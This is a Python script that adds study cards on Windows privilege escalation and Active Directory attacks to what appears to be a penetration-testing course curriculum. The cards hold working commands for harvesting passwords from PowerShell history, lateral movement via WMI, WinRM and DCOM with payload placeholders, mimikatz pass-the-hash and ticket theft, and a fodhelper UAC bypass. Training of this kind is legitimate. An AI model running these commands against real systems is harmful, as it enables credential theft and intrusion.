#!/usr/bin/env python3
"""Fill the Windows privesc / post-exploitation gaps found by comparing the
curriculum against the PEN-200 course and the official HackTrack mentor
sessions (see the student's Notion gap-check, page 15).

Everything here is ADDITIVE: three new cards for techniques that were absent
entirely (PowerShell history/transcripts; native no-impacket lateral movement;
overpass-the-hash / pass-the-ticket), plus a few `alternatives` appended to
existing cards for the fodhelper UAC bypass and the UAC-remote-restriction note.
No existing prose is rewritten. Tokens follow the engine ($IP host-actions,
$DC_IP domain-actions, user/'password' creds so PtH substitution still works).

Load, mutate by id/index, dump with the repo's exact json settings.
"""
import json, io

SRC = 'curriculum.json'
d = json.load(io.open(SRC, encoding='utf-8'))
by = {i['id']: i for i in d}
idx = {i['id']: n for n, i in enumerate(d)}

# --- NEW CARD 1: PowerShell history, transcripts & stored secrets -----------
# Gap: PSReadline/HistorySavePath/transcript hunting absent (grep = 0 hits).
ps_hist = {
    "id": "v3-wpe-14",
    "phase": "Standalone: Windows Privilege Escalation",
    "title": "PowerShell history, transcripts & stored secrets",
    "description": "PowerShell leaks credentials in three durable places most "
        "people miss: the per-user PSReadLine history file (survives Clear-History "
        "and reboots), enabled transcription logs, and Script Block logging. "
        "Admins routinely paste plaintext passwords into ConvertTo-SecureString / "
        "PSCredential one-liners that land in these files.",
    "commands": [
        {"cmd": "type %APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt",
         "explanation": "The real history file - per user, on disk. Read it for every user folder you can reach, not just your own."},
        {"cmd": "powershell -c \"(Get-PSReadlineOption).HistorySavePath\"",
         "explanation": "Prints the exact history-file path for the current user if the default above does not exist."},
        {"cmd": "dir /s /b C:\\Users\\*\\Transcripts\\ C:\\Transcripts\\ 2>nul & type C:\\Users\\Public\\Transcripts\\*.txt 2>nul",
         "explanation": "Find and read PowerShell transcription logs - they record whole sessions including typed secrets."},
        {"cmd": "powershell -c \"Get-WinEvent Microsoft-Windows-PowerShell/Operational | ? Id -eq 4104 | % { $_.Message } | Select-String -Pattern 'pass','cred','secret','key'\"",
         "explanation": "Script Block logging (event 4104) keeps the text of executed scripts - grep it for secrets."},
    ],
    "links": [
        {"label": "HackTricks - PowerShell history/transcripts",
         "url": "https://book.hacktricks.wiki/en/windows-hardening/basic-powershell-for-pentesters/index.html"},
    ],
    "tools": [
        {"label": "WinPEAS (collects these automatically)",
         "url": "https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS"},
        {"label": "LaZagne",
         "url": "https://github.com/AlessandroZ/LaZagne"},
    ],
    "guides": [
        {"label": "PEN-200: Information Goldmine PowerShell (module 17.1.4 territory)",
         "url": "https://book.hacktricks.wiki/en/windows-hardening/basic-powershell-for-pentesters/index.html"},
    ],
    "kind": "check",
    "objective": "Recover plaintext or hashed credentials from PowerShell history, "
        "transcripts and script-block logs, then reuse them.",
    "env": "windows",
    "prereqs": [
        {"text": "A shell on the target", "need": "shell"},
        {"text": "Ideally read access to other users' profile folders (more history = more creds) - some need privesc first"},
    ],
    "expected": "The history file prints the user's recent commands; a privileged "
        "admin's history often contains a ConvertTo-SecureString or PSCredential "
        "line with a plaintext password, a mapped-drive password, or a service "
        "account logon. Transcripts print full session text. 4104 events print "
        "executed script bodies. An empty or missing file, or 'cannot find path', "
        "just means that logging source is off for that user - not an error.",
    "interpretation": "This is a credential-hunting step, not an escalation on its "
        "own: the win is a password or hash you can reuse here (runas / RDP / "
        "evil-winrm) or against another box. The most common find is a plaintext "
        "password inside a ConvertTo-SecureString '...' call. runas from a non-GUI "
        "shell will not accept the password prompt, so use the found cred with "
        "evil-winrm, RDP, or a PtH tool instead. A clean sweep of every readable "
        "history/transcript with nothing sensitive is a real result - record it "
        "done_none and move on. Note that your own current session's history is not "
        "written until the session ends, so reading another user's file (after "
        "escalating, or via a readable profile) is where the value is.",
    "decision": [
        {"set": "done_find", "when": "A usable credential or hash recovered - take it to credential reuse / lateral movement"},
        {"set": "done_none", "when": "Every readable history/transcript/4104 source checked, nothing sensitive - no secrets here"},
        {"set": "blocked", "when": "You can only read your own (empty) history and other profiles need privesc first - come back after escalating"},
    ],
    "alternatives": [
        {"cmd": "Get-History",
         "explanation": "In-session history only - usually short and often cleared. The on-disk PSReadLine file above is the real target.",
         "note": "Not the same as the persistent file."},
        {"cmd": "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings\\ /s 2>nul",
         "explanation": "Proxy/creds sometimes stored in HKCU - a related stored-secret spot.",
         "note": "Low hit rate; part of the same sweep."},
    ],
    "seeAlso": [{"id": "v3-sa-41", "title": "Password hunting on Windows",
                 "why": "File/registry credential hunting - run both together"}],
}

# --- NEW CARD 2: native lateral movement (no impacket) ----------------------
# Gap: winrs / wmic /node / Invoke-CimMethod / MMC20 / Enter-PSSession all 0.
native_lat = {
    "id": "v3-ad-7a",
    "phase": "AD Set: Lateral Movement",
    "title": "Native lateral movement (living off the land, no impacket)",
    "description": "When you have a shell on a domain-joined Windows host (not Kali) "
        "and creds for an account that is local admin elsewhere, you can move with "
        "built-in Windows tooling instead of impacket. Useful when you are proxying "
        "through a pivot, when impacket over the tunnel is flaky, or when the shell "
        "is interactive and you just want the next box.",
    "commands": [
        {"cmd": "winrs -r:$HOSTNAME -u:user -p:'password' \"whoami /all\"",
         "explanation": "WinRM from a Windows shell (5985/5986). Needs the account in Remote Management Users or local admin on the target. Runs as that user."},
        {"cmd": "wmic /node:$HOSTNAME /user:user /password:'password' process call create \"cmd /c <payload>\"",
         "explanation": "WMI process-create over RPC 135 + high ports. Needs local admin. ReturnValue 0 = started (blind - pair with a reverse shell)."},
        {"cmd": "powershell -c \"$s=New-PSSession -ComputerName $HOSTNAME -Credential (Get-Credential); Enter-PSSession $s\"",
         "explanation": "PowerShell Remoting session - the cleanest interactive route when WinRM is open and you have creds."},
        {"cmd": "powershell -c \"$d=[Activator]::CreateInstance([type]::GetTypeFromProgID('MMC20.Application','$IP')); $d.Document.ActiveView.ExecuteShellCommand('cmd',$null,'/c <payload>','7')\"",
         "explanation": "DCOM (MMC20) lateral exec - needs local admin + RPC 135, and is less-monitored than PsExec."},
    ],
    "links": [
        {"label": "HackTricks - lateral movement",
         "url": "https://book.hacktricks.wiki/en/windows-hardening/lateral-movement/index.html"},
    ],
    "tools": [
        {"label": "Built into Windows (winrs, wmic, PowerShell, DCOM)",
         "url": "https://lolbas-project.github.io/"},
    ],
    "guides": [
        {"label": "HackTricks - WmiExec / WinRM / DCOM",
         "url": "https://book.hacktricks.wiki/en/windows-hardening/lateral-movement/index.html"},
    ],
    "kind": "reference",
    "objective": "Move to another domain host from a Windows foothold using built-in "
        "tools, without transferring impacket or crossing a flaky tunnel.",
    "env": "windows",
    "prereqs": [
        {"text": "A validated domain credential or you are already in a domain session", "need": "cred"},
        {"text": "The target account is local admin (wmic/DCOM) or in Remote Management Users (winrs/PSRemoting) on the destination"},
    ],
    "expected": "winrs / Enter-PSSession return command output or an interactive "
        "prompt as the user. wmic and DCOM are blind - ReturnValue 0 means the "
        "process started; you confirm via your listener. 'Access is denied' means "
        "the account is valid but not admin / not in the right group on that host - "
        "a rights answer, not a broken command.",
    "interpretation": "Pick the method by the access you need: winrs, PSRemoting and "
        "wmic/DCOM all run as the USER (good for reading that user's files), whereas "
        "impacket psexec/smbexec give SYSTEM. Kerberos-based moves need the target's "
        "HOSTNAME, not its IP - an IP forces NTLM and will fail where only Kerberos "
        "is allowed, so prefer $HOSTNAME here. If you only have an NT hash, these "
        "native tools cannot pass it directly: use overpass-the-hash first to get a "
        "ticket, or fall back to the impacket PtH card. The WinRM double-hop also "
        "bites here - a second network hop (e.g. querying the DC) from inside a "
        "winrs/PSRemoting session fails without CredSSP; run such commands from an "
        "RDP session or straight from Kali instead.",
    "alternatives": [
        {"cmd": "sc \\\\$HOSTNAME create svc binpath= \"cmd /c <payload>\" start= auto && sc \\\\$HOSTNAME start svc",
         "explanation": "Remote service create over SMB - the manual PsExec. Needs local admin; noisy and leaves a service.",
         "note": "Clean up the service afterwards."},
    ],
    "seeAlso": [{"id": "v3-ad-7", "title": "PsExec / WMI / WinRM",
                 "why": "The impacket/nxc versions of the same goal, from Kali"}],
}

# --- NEW CARD 3: overpass-the-hash & pass-the-ticket ------------------------
# Gap: sekurlsa::pth / tickets export+ptt as a usable workflow absent.
opth = {
    "id": "v3-adx-12",
    "phase": "AD Set: Domain Escalation",
    "title": "Overpass-the-hash & pass-the-ticket",
    "description": "Turn an NT hash into a full Kerberos logon (overpass-the-hash), "
        "or reuse a stolen TGT/TGS (pass-the-ticket). Lets you authenticate with "
        "Kerberos - and reach services that refuse NTLM - when all you have is a "
        "hash or an exported ticket.",
    "commands": [
        {"cmd": "mimikatz.exe \"privilege::debug\" \"sekurlsa::pth /user:user /domain:domain.local /ntlm:<NTHASH> /run:powershell\" \"exit\"",
         "explanation": "Overpass-the-hash: spawns a PowerShell whose logon uses the NT hash. New process has no ticket yet - trigger one next."},
        {"cmd": "net use \\\\$DC_HOST\\sysvol",
         "explanation": "From the OPtH process, any domain action requests a real TGT/TGS - check with klist afterwards."},
        {"cmd": "mimikatz.exe \"privilege::debug\" \"sekurlsa::tickets /export\" \"exit\"",
         "explanation": "Pass-the-ticket harvesting: dump all cached .kirbi tickets to disk."},
        {"cmd": "mimikatz.exe \"kerberos::ptt [0;abc]-2-0-...-user@service-host.kirbi\" \"exit\"",
         "explanation": "Inject a chosen ticket into the current session; klist to confirm, then use it with a Kerberos-aware tool."},
    ],
    "links": [
        {"label": "HackTricks - Pass the Ticket",
         "url": "https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/pass-the-ticket.html"},
    ],
    "tools": [
        {"label": "mimikatz", "url": "https://github.com/gentilkiwi/mimikatz"},
        {"label": "Rubeus", "url": "https://github.com/GhostPack/Rubeus"},
    ],
    "guides": [
        {"label": "HackTricks - Over Pass the Hash / Pass the Key",
         "url": "https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/over-pass-the-hash-pass-the-key.html"},
    ],
    "kind": "reference",
    "objective": "Authenticate over Kerberos using a stolen NT hash or ticket, "
        "including to services that reject NTLM.",
    "env": "windows",
    "prereqs": [
        {"text": "Local admin / SeDebugPrivilege for sekurlsa (pth and ticket export read LSASS)", "need": "root"},
        {"text": "An NT hash (for OPtH) or access to a session holding the ticket you want (for PtT)", "need": "cred"},
    ],
    "expected": "sekurlsa::pth opens a new PowerShell window; klist in it is empty "
        "until you touch a domain resource, then shows a TGT/TGS. tickets /export "
        "writes .kirbi files to the current directory. A successful ptt prints "
        "'Ticket successfully imported!' and klist then lists it.",
    "interpretation": "Overpass-the-hash matters specifically when a target speaks "
        "Kerberos only, or you want to look like a normal Kerberos logon rather than "
        "NTLM. The trap is the fresh process has no ticket yet - do one domain action "
        "(net use, dir \\\\host\\share) to mint it before expecting klist to show "
        "anything. For pass-the-ticket, use the HOSTNAME the ticket was issued for; a "
        "TGS is bound to one SPN/host and will not work elsewhere. Rubeus is the "
        "quieter alternative to mimikatz on current, Defender-watched hosts. From "
        "Kali, the impacket equivalent is exporting KRB5CCNAME and running psexec.py "
        "-k -no-pass - the same idea without touching the Windows box.",
    "alternatives": [
        {"cmd": ".\\Rubeus.exe asktgt /user:user /rc4:<NTHASH> /ptt",
         "explanation": "Rubeus overpass-the-hash: request a TGT from the hash and inject it directly - no LSASS write, quieter than mimikatz.",
         "note": "/aes256 is stealthier still if you have the AES key."},
        {"cmd": "export KRB5CCNAME=ticket.ccache && impacket-psexec -k -no-pass domain.local/user@$HOSTNAME",
         "explanation": "From Kali: use a converted .ccache ticket with impacket (ticketConverter.py turns .kirbi into .ccache).",
         "note": "Needs clock sync with the DC (ntpdate $DC_IP)."},
    ],
    "seeAlso": [{"id": "v3-adx-7", "title": "Mimikatz reference commands",
                 "why": "Where the hashes and tickets come from"}],
}

# Insert the three new cards right after a sensible sibling, so the phase stays
# grouped (build-curriculum / app.js order follows the list order).
def insert_after(anchor_id, card):
    assert card['id'] not in by, card['id'] + ' already exists'
    d.insert(idx_now(anchor_id) + 1, card)

def idx_now(_id):
    return next(n for n, i in enumerate(d) if i['id'] == _id)

insert_after('v3-wpe-13', ps_hist)      # end of Standalone Windows PrivEsc
insert_after('v3-ad-7', native_lat)     # next to PsExec/WMI/WinRM
insert_after('v3-adx-11', opth)         # end of Domain Escalation refs

# --- Additive tweaks to existing cards (append alternatives only) -----------
# fodhelper UAC bypass: the card is titled "...UAC bypass" but ships no method.
by['v3-sa-42'].setdefault('alternatives', []).append({
    "cmd": "reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /v DelegateExecute /t REG_SZ /d \"\" /f & reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /ve /t REG_SZ /d \"cmd /c C:\\Windows\\Temp\\rev.exe\" /f & C:\\Windows\\System32\\fodhelper.exe",
    "explanation": "fodhelper auto-elevates and reads this HKCU key - a real medium->high UAC bypass for an admin, unlike the consent-prompt RunAs. Delete the key after.",
    "note": "Only works if you are already a local admin at medium integrity; not a new-account privesc.",
})

# UAC remote restrictions: why PtH as a non-RID-500 local admin fails.
by['v3-ad-7'].setdefault('alternatives', []).append({
    "cmd": "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v LocalAccountTokenFilterPolicy",
    "explanation": "If PtH/exec as a LOCAL admin that is not RID-500 fails, UAC remote token filtering is why: this value = 1 disables it. Built-in Administrator (RID 500) is exempt.",
    "note": "Explains an 'access denied' that looks like wrong creds. Setting it needs admin already.",
})

io.open(SRC, 'w', encoding='utf-8').write(
    json.dumps(d, indent=1, ensure_ascii=False) + '\n')
print('ok', len(d), 'tasks')
